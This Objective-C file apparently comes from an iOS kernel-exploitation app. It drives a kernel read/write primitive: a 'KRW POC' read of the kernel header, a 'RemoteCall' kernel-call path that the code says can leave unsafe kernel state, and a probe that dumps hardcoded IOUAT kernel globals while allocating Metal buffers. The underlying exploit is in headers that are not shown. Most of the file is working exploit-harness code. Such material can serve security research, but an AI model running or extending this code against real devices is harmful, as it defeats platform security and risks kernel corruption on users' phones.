#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>
#include <sys/sysctl.h>
#import <Metal/Metal.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (IOUAT object probe via KRW)

// The four SPTM UAT endpoints (REMOVE_CTX_ID / UNMAP_CONTINUE /
// PREPARE_FW_UNMAP_CONTINUE / UNMAP_TABLE) are driven by the kernel's
// IOUnifiedAddressTranslator (IOUAT) class. iouat_bootstrap (kernel text
// 0xfffffff00a9830f4) keeps its state in kernel globals at
// 0xfffffff00ad6a510 (mode), +0x518 (state), +0x520 (debug), +0x528,
// +0x530 (instance pointer). This probe reads those globals with KRW, dumps
// the instance, then allocates/frees Metal buffers and re-reads to look for
// unmap activity. It only reads kernel memory; no kernel writes.

static uint64_t RootReadK64(uint64_t address) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return 0;
    return value;
}

static void RootEmitHex(void (^emit)(NSString*), NSString* tag, uint64_t address, size_t length) {
    uint8_t bytes[0x80];
    if (length > sizeof(bytes)) length = sizeof(bytes);
    if (krw_kreadbuf(address, bytes, length) != KRWStatusOK) {
        emit([NSString stringWithFormat:@"%@ unreadable %#llx", tag, address]);
        return;
    }
    NSMutableString* line = [NSMutableString stringWithFormat:@"%@ %#llx:", tag, address];
    for (size_t i = 0; i < length; ++i) {
        [line appendFormat:@"%@%02x", (i % 8 == 0) ? @" " : @"", bytes[i]];
    }
    emit(line);
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: IOUAT object probe");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      uint64_t base = 0xfffffff00ad6a000ULL + slide;
      uint64_t mode = RootReadK64(base + 0x510);
      uint64_t state = RootReadK64(base + 0x518);
      uint64_t debug = RootReadK64(base + 0x520);
      uint64_t s528 = RootReadK64(base + 0x528);
      uint64_t instance = RootReadK64(base + 0x530);
      emit([NSString stringWithFormat:@"iouat globals base=%#llx mode=%#llx state=%#llx debug=%#llx s528=%#llx inst=%#llx",
            base, mode, state, debug, s528, instance]);
      if (instance && RCDemoKernelPointer(instance)) {
          RootEmitHex(emit, @"inst", instance, 0x80);
      } else {
          emit(@"iouat instance pointer is empty");
      }

      id<MTLDevice> device = MTLCreateSystemDefaultDevice();
      emit([NSString stringWithFormat:@"metal device=%@", device ? device.name : @"(nil)"]);
      if (device) {
          const NSUInteger count = 64, length = 1 << 16;
          NSMutableArray* buffers = [NSMutableArray arrayWithCapacity:count];
          for (NSUInteger i = 0; i < count; ++i) {
              id<MTLBuffer> buffer = [device newBufferWithLength:length options:MTLResourceStorageModeShared];
              if (buffer) [buffers addObject:buffer];
          }
          emit([NSString stringWithFormat:@"allocated %lu buffers (%lu bytes each)", (unsigned long)buffers.count, (unsigned long)length]);
          [buffers removeAllObjects];
          buffers = nil;
          usleep(800 * 1000);
      }
      uint64_t mode2 = RootReadK64(base + 0x510);
      uint64_t state2 = RootReadK64(base + 0x518);
      uint64_t s528b = RootReadK64(base + 0x528);
      uint64_t instance2 = RootReadK64(base + 0x530);
      emit([NSString stringWithFormat:@"after metal mode=%#llx state=%#llx s528=%#llx inst=%#llx", mode2, state2, s528b, instance2]);
      if (instance2 && RCDemoKernelPointer(instance2)) {
          RootEmitHex(emit, @"inst2", instance2, 0x80);
      }
      krw_deinit();
      finish(YES);
    });
}
